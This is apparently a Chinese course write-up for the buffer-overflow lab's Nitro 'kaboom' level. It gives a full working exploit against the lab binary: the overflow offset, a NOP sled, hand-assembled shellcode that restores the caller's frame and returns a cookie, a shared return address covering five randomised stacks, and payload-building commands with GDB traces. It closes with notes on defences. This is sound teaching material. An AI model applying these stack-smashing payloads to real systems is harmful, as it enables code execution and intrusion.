# kaboom（扩展）一次成功能说明每次都可靠吗？

[实验五](../实验五.pdf)的扩展题 kaboom 对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 5。它要在 Nitro 模式下、在**同一个进程**里连续满足五次相同要求：`getbufn` 返回 cookie 到 `testn`，同时不破坏 `testn` 需要的栈状态。每次调用的缓冲区绝对地址都不同，因此答案不能只依赖一个固定栈地址。下面的地址、寄存器和运行结果来自 2026-12-26 在 SSH 服务器上对 `materials/bufbomb`（userid `20241003223`，cookie `0x6a64d17e`）的复核。

## Nitro 和普通模式差在哪里

`bufbomb -n` 把 `launch` 的参数从 0 改成 1，主程序在一次运行中调用 `launcher` 五次；每次 `launch` 都用 `random()` 得到一个随机的栈偏移，在调用 `testn` 之前把 `%esp` 再减去一段按 16 对齐的空间。GDB 在五次进入 `getbufn` 之后、`Gets` 返回时读到的缓冲区地址如下：

```text
0x556830d1
0x55683071
0x55683101
0x556830f1
0x556830c1
```

它们相差 16 的倍数，不是同一个常数。`testn` 调用的函数也从 `getbuf` 换成了 `getbufn`，后者的缓冲区更大：

```sh
objdump -M att --no-show-raw-insn --disassemble=getbufn materials/bufbomb
```

```asm
08049c5a <getbufn>:
 8049c5a: push   %ebp
 8049c5b: mov    %esp,%ebp
 8049c5d: sub    $0x2e8,%esp
 8049c63: sub    $0xc,%esp
 8049c66: lea    -0x2df(%ebp),%eax
 8049c6c: push   %eax
 8049c6d: call   8049709 <Gets>
 8049c72: add    $0x10,%esp
 8049c75: mov    $0x1,%eax
 8049c7a: leave
 8049c7b: ret
```

缓冲区从 `$ebp-0x2df` 开始。和普通模式一样，保存的 `%ebp` 在 `$ebp`，返回地址在 `$ebp+4`；从缓冲区起点到返回地址的偏移是 `0x2df + 4 = 0x2e3 = 739` 字节。因为缓冲区更大，我们有机会在它前面铺一条足够长的 NOP 滑道，让**同一个固定入口地址**在五轮不同的缓冲地址上都落到滑道内。

## 用一段固定的入口地址覆盖五轮的返回地址

[t06-kaboom 的 make_payload.py](make_payload.py) 从偏移 0 开始放 300 个 `0x90`（NOP），后面紧接机器码：

```text
8d 6c 24 28           lea 0x28(%esp),%ebp
b8 7e d1 64 6a        mov $0x6a64d17e,%eax
68 fe 95 04 08        push $0x080495fe
c3                    ret
```

然后填充到偏移 735（`0x2df`）。偏移 735–738 写 `0x00000000` 作为旧的 `%ebp` 占位；偏移 739–742 写 `0x55683140`，即 `NITRO_TARGET`。整个有效输入长 743 字节，`hex2raw` 再加上最终换行，文件为 744 字节。

为什么返回地址是 `0x55683140`？它是五条 NOP 滑道中的一个公共地址。逐次比较：

| 本次缓冲区起点 | `0x55683140 - 起点` | 滑道长度 | 是否落在 300 个 NOP 内 |
|---:|---:|---:|---|
| `0x556830d1` | `0x6f` = 111 | 300 | 是 |
| `0x55683071` | `0xcf` = 207 | 300 | 是 |
| `0x55683101` | `0x3f` = 63 | 300 | 是 |
| `0x556830f1` | `0x4f` = 79 | 300 | 是 |
| `0x556830c1` | `0x7f` = 127 | 300 | 是 |

五条地址都在 `NITRO_TARGET` 之下（差 63 到 207 字节），`ret` 会先执行一段 NOP，再执行位于 `起点 + 300` 的机器码。换一个目标地址，窗口一偏移就可能落到某个缓冲区的滑道之外，所以这里要选一个所有轮次都覆盖的地址。

## 代码怎样恢复 testn 而不只是返回 cookie

`getbufn` 的 `leave` 会把我们写在偏移 735 的 0 弹出到 `%ebp`，于是 `%ebp` 暂时为 0；但这时 `leave` 之后的 `%esp` 正好等于 `getbufn` 原 `$ebp + 8`。缓冲区里的第一条指令 `lea 0x28(%esp),%ebp` 用当前栈指针重新算出 `testn` 原来使用的 `%ebp`：`$esp + 0x28`。

例如本次第一轮的 GDB 记录中，`getbufn` 的 `$ebp = 0x556833b0`，它的调用者 `testn` 在调用前读到的 `$ebp = 0x556833e0`；两者正好相差 `0x30`，也就是如果当时 `%esp` 为 `0x556833b8`，加 `0x28` 就得到 `0x556833e0`。接下来的 `mov $0x6a64d17e,%eax` 把 cookie 放进返回值；`push $0x080495fe` 把 `testn` 里 `call getbufn` 的下一条指令地址压栈；`ret` 回到 `0x80495fe`。

`0x80495fe` 的指令是 `mov %eax,-0xc(%ebp)`。因为 `%esp` 也已经回到 `getbufn` 返回后的位置，`testn` 会继续调用 `uniqueval()`，比较保存在 `-0x24(%ebp)` 的旧值，执行 `val == cookie` 检查，然后打印成功消息并调用 `validate(5)`。如果只把 `%eax` 设为 cookie 而不恢复 `%ebp`，`mov %eax,-0xc(%ebp)` 就会写入无效地址，这一轮不能算成功。

## 用原程序验证

先生成一份原始输入，再把同一份输入重复五次喂给**同一个** `bufbomb -n` 进程：

```sh
cd labs/lab05
make -B build/t06-kaboom.hex
materials/hex2raw < build/t06-kaboom.hex > /tmp/lab05-kaboom.raw
for i in 1 2 3 4 5; do cat /tmp/lab05-kaboom.raw; done | \
  ./materials/bufbomb -n -u 20241003223
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:KABOOM!: getbufn returned 0x6a64d17e
Keep going
Type string:KABOOM!: getbufn returned 0x6a64d17e
Keep going
Type string:KABOOM!: getbufn returned 0x6a64d17e
Keep going
Type string:KABOOM!: getbufn returned 0x6a64d17e
Keep going
Type string:KABOOM!: getbufn returned 0x6a64d17e
VALID
NICE JOB!
exit=0
```

这份输出里 `KABOOM!` 出现五次，`Keep going` 出现四次，最后一次才是 `VALID` 和 `NICE JOB!`。前四轮打印 `Keep going` 是因为程序内部还在等待后续轮次，不代表某轮失败；第五轮出现 `VALID` 也不代表前四轮都成功。要确认五轮都成功，应数 `KABOOM!` 的五行，或者结合 GDB 在五轮的返回值。单看最终退出码或只 grep 一行 `VALID` 都不够。

## 在 GDB 中看五轮的地址和恢复后的帧

先把五份二进制输入拼成一个文件，再在 `getbufn` 的 `Gets` 返回处和 `testn` 的 `0x80495fe` 处设断点，分别在每次命中时打印当前缓冲区、`getbufn` 的帧指针和 `testn` 的帧指针：

```sh
for i in 1 2 3 4 5; do cat /tmp/lab05-kaboom.raw; done > /tmp/lab05-kaboom5.raw
```

```gdb
set pagination off
break *0x8049c72
commands
silent
printf "buf=%p getbufn_ebp=%p testn_ebp=%p\n", $ebp-0x2df, $ebp, $ebp+0x30
continue
end
break *0x80495fe
commands
silent
printf "testn resumed: eax=%x ebp=%p\n", $eax, $ebp
continue
end
run -n -u 20241003223 < /tmp/lab05-kaboom5.raw
```

`/tmp/lab05-kaboom5.raw` 是上面那份输入连续拼接五次得到的文件。关键输出：

```text
buf=0x556830d1 getbufn_ebp=0x556833b0 testn_ebp=0x556833e0
testn resumed: eax=6a64d17e ebp=0x556833e0
buf=0x55683071 getbufn_ebp=0x55683350 testn_ebp=0x55683380
testn resumed: eax=6a64d17e ebp=0x55683380
buf=0x55683101 getbufn_ebp=0x556833e0 testn_ebp=0x55683410
testn resumed: eax=6a64d17e ebp=0x55683410
buf=0x556830f1 getbufn_ebp=0x556833d0 testn_ebp=0x55683400
testn resumed: eax=6a64d17e ebp=0x55683400
buf=0x556830c1 getbufn_ebp=0x556833a0 testn_ebp=0x556833d0
testn resumed: eax=6a64d17e ebp=0x556833d0
```

每次 `testn` 恢复后的 `%ebp` 都等于调用前 `$ebp + 0x30`，也等于 `getbufn` 帧里由 `lea 0x28(%esp),%ebp` 算出的值；五次的 `%eax` 都是 cookie。`getbufn` 的 `%ebp` 每轮不同，说明写死一个缓冲区绝对地址不能通过所有轮次。注意，保存的 `%ebp` 槽已经被我们改成 0，所以 `testn_ebp` 是靠代码重算的，不是从被覆盖的槽里读回来的。

## 为什么一次成功不够

GDB 记录显示五次调用的缓冲区从 `0x55683071` 到 `0x55683101` 变化，每次调用由不同的随机栈偏移产生。只针对某一次运行写死栈地址的 payload 可能在那一轮命中，下一轮就落到别处。这里同时能通过的三个条件缺一不可：入口地址必须落在五条滑道中；缓冲区的 NOP 滑道必须用同一个绝对地址衔接；代码必须恢复 `testn` 的 `%ebp` 和 `%esp` 后才能返回。五次调用都由同一个 `bufbomb` 进程完成，因此 `validate(5)` 的累计状态也能在进程内延续到最后一次。

防守这类攻击，除了前面关卡的无边界复制、返回地址覆盖和可执行映射问题之外，还需要**每次调用的地址随机化真正独立**：如果只随机一次或地址差落在可预测的小范围，攻击者就能用一段 NOP 滑道覆盖所有可能位置。禁止执行 mmap 区能直接挡住滑道上的机器码；栈金丝雀和不让函数写到返回地址能挡住改写；若还用 `fgets` 限长，则根本没有溢出这一步。绕开这些保护只靠一次通过没有意义，必须按题意在多轮、同一进程的真实执行中验证。

[源码](make_payload.py) · [配套的简短说明](../details/t06-kaboom.md) · [上题](../t05-boom/README.md) · [实验目录](../README.md)
